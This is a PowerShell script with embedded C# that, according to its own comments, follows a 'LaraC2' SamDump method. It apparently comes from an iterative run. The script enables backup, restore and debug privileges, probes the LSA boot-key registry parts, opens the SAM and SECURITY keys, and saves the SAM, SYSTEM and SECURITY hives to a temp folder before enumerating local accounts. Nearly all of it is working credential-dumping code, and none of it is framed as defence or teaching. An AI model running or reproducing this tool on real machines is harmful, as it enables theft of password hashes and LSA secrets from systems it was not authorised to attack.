$ErrorActionPreference = "Continue"
Write-Output "=== ITERATION 2: SAM/SYSTEM/SECURITY DIRECT REGISTRY ACCESS ==="
Write-Output "Host: $env:COMPUTERNAME | PID: $PID"

# LaraC2 proven method: RegOpenKeyEx + RegSaveKey with proper privilege escalation
# Previous iteration failed with RegSaveKeyEx err=87 (wrong function signature)
# This uses the EXACT LaraC2 SamDump.ps1 approach

$samCode = @"
using System;
using System.Runtime.InteropServices;
public class SamR2 {
    [DllImport("advapi32.dll", SetLastError=true)]
    public static extern int RegOpenKeyEx(IntPtr hKey, string subKey, int options, int samDesired, out IntPtr result);
    [DllImport("advapi32.dll", SetLastError=true)]
    public static extern int RegQueryValueEx(IntPtr hKey, string valueName, IntPtr reserved,
        out int type, byte[] data, ref int dataSize);
    [DllImport("advapi32.dll", SetLastError=true)]
    public static extern int RegSaveKey(IntPtr hKey, string file, IntPtr securityAttributes);
    [DllImport("advapi32.dll", SetLastError=true)]
    public static extern int RegCloseKey(IntPtr hKey);
    [DllImport("advapi32.dll", SetLastError=true)]
    public static extern bool OpenProcessToken(IntPtr h, int access, out IntPtr token);
    [DllImport("advapi32.dll", SetLastError=true)]
    public static extern bool LookupPrivilegeValue(string sys, string name, out long luid);
    [DllImport("advapi32.dll", SetLastError=true)]
    public static extern bool AdjustTokenPrivileges(IntPtr token, bool disableAll,
        ref TOKEN_PRIVILEGES newState, int bufLen, IntPtr prev, IntPtr retLen);
    [DllImport("kernel32.dll")]
    public static extern IntPtr GetCurrentProcess();
    [DllImport("kernel32.dll")]
    public static extern bool CloseHandle(IntPtr h);

    [StructLayout(LayoutKind.Sequential)]
    public struct TOKEN_PRIVILEGES { public int Count; public long Luid; public int Attr; }

    public static IntPtr HKEY_LOCAL_MACHINE = new IntPtr(unchecked((int)0x80000002));
    public const int KEY_READ = 0x20019;
    public const int KEY_ALL_ACCESS = 0xF003F;

    public static string EnablePriv(string name) {
        IntPtr tok;
        if (!OpenProcessToken(GetCurrentProcess(), 0x0028, out tok)) return "TOKEN_FAIL";
        long luid;
        LookupPrivilegeValue(null, name, out luid);
        TOKEN_PRIVILEGES tp = new TOKEN_PRIVILEGES { Count = 1, Luid = luid, Attr = 2 };
        AdjustTokenPrivileges(tok, false, ref tp, 0, IntPtr.Zero, IntPtr.Zero);
        int err = Marshal.GetLastWin32Error();
        CloseHandle(tok);
        return err == 0 ? "OK" : "ERR_" + err;
    }

    public static string SaveHive(string hiveName, string outPath) {
        IntPtr hKey = IntPtr.Zero;
        int status = RegOpenKeyEx(HKEY_LOCAL_MACHINE, hiveName, 0, KEY_READ, out hKey);
        if (status != 0) return "OPEN_FAIL_" + status;
        int saveResult = RegSaveKey(hKey, outPath, IntPtr.Zero);
        RegCloseKey(hKey);
        if (saveResult != 0) return "SAVE_FAIL_" + saveResult;
        return "SUCCESS";
    }

    public static string ReadBootKeyParts() {
        string result = "";
        string[] parts = new string[] { "JD", "Skew1", "GBG", "Data" };
        foreach (string part in parts) {
            IntPtr hKey = IntPtr.Zero;
            int status = RegOpenKeyEx(HKEY_LOCAL_MACHINE,
                "SYSTEM\\CurrentControlSet\\Control\\Lsa\\" + part, 0, KEY_READ, out hKey);
            if (status == 0) {
                result += part + "=OK ";
                RegCloseKey(hKey);
            } else {
                result += part + "=FAIL_" + status + " ";
            }
        }
        return result;
    }

    public static string ReadSamUsers() {
        IntPtr hKey = IntPtr.Zero;
        int status = RegOpenKeyEx(HKEY_LOCAL_MACHINE,
            "SAM\\SAM\\Domains\\Account\\Users\\Names", 0, KEY_READ, out hKey);
        if (status != 0) return "SAM_OPEN_FAIL_" + status;
        RegCloseKey(hKey);
        return "SAM_USERS_ACCESSIBLE";
    }

    public static string ReadSecurityPolicy() {
        IntPtr hKey = IntPtr.Zero;
        int status = RegOpenKeyEx(HKEY_LOCAL_MACHINE,
            "SECURITY\\Policy\\PolEKList", 0, KEY_READ, out hKey);
        if (status != 0) {
            // Try SECURITY root
            status = RegOpenKeyEx(HKEY_LOCAL_MACHINE, "SECURITY", 0, KEY_READ, out hKey);
            if (status != 0) return "SECURITY_OPEN_FAIL_" + status;
            RegCloseKey(hKey);
            return "SECURITY_ROOT_OK(policy_denied)";
        }
        RegCloseKey(hKey);
        return "SECURITY_POLICY_ACCESSIBLE";
    }
}
"@

try {
    Add-Type -TypeDefinition $samCode -Language CSharp

    # Step 1: Enable required privileges
    Write-Output "[PRIVILEGES]"
    $p1 = [SamR2]::EnablePriv("SeBackupPrivilege")
    $p2 = [SamR2]::EnablePriv("SeRestorePrivilege")
    $p3 = [SamR2]::EnablePriv("SeDebugPrivilege")
    Write-Output "  SeBackup=$p1 SeRestore=$p2 SeDebug=$p3"

    # Step 2: Direct registry reads (no file save needed)
    Write-Output "`n[BOOT_KEY]"
    $bootKey = [SamR2]::ReadBootKeyParts()
    Write-Output "  LSA boot key parts: $bootKey"

    Write-Output "`n[SAM_USERS]"
    $samUsers = [SamR2]::ReadSamUsers()
    Write-Output "  SAM user access: $samUsers"

    Write-Output "`n[SECURITY_POLICY]"
    $secPol = [SamR2]::ReadSecurityPolicy()
    Write-Output "  Security policy: $secPol"

    # Step 3: Save hives to files (LaraC2 method - RegOpenKeyEx + RegSaveKey)
    Write-Output "`n[HIVE_SAVE]"
    $outDir = "$env:TEMP\hives_$(Get-Date -Format 'yyyyMMddHHmmss')"
    New-Item -ItemType Directory -Path $outDir -Force | Out-Null

    foreach ($hive in @("SAM", "SYSTEM", "SECURITY")) {
        $outFile = Join-Path $outDir "$hive.hiv"
        # Delete if exists (RegSaveKey fails if file exists)
        if (Test-Path $outFile) { Remove-Item $outFile -Force }
        $result = [SamR2]::SaveHive($hive, $outFile)
        if ($result -eq "SUCCESS" -and (Test-Path $outFile)) {
            $sz = (Get-Item $outFile).Length
            Write-Output "  $hive : $result ($sz bytes) at $outFile"
            # Read first 16 bytes to confirm it's a valid hive
            $header = [System.IO.File]::ReadAllBytes($outFile) | Select-Object -First 16
            $headerHex = ($header | ForEach-Object { $_.ToString("X2") }) -join " "
            Write-Output "    Header: $headerHex"
            # Clean up
            Remove-Item $outFile -Force
        } else {
            Write-Output "  $hive : $result"
        }
    }
    # Clean up dir
    Remove-Item $outDir -Force -Recurse -ErrorAction SilentlyContinue

    # Step 4: Enumerate local users via WMI
    Write-Output "`n[LOCAL_USERS]"
    try {
        $searcher = New-Object System.Management.ManagementObjectSearcher("SELECT Name, SID, Disabled FROM Win32_UserAccount WHERE LocalAccount=True")
        foreach ($u in $searcher.Get()) {
            Write-Output "  User: $($u['Name'].ToString().PadRight(20)) SID: $($u['SID']) Disabled: $($u['Disabled'])"
        }
    } catch { Write-Output "  WMI user enum failed: $_" }

} catch { Write-Output "  SAM access error: $_" }

Write-Output "`n=== DONE ==="
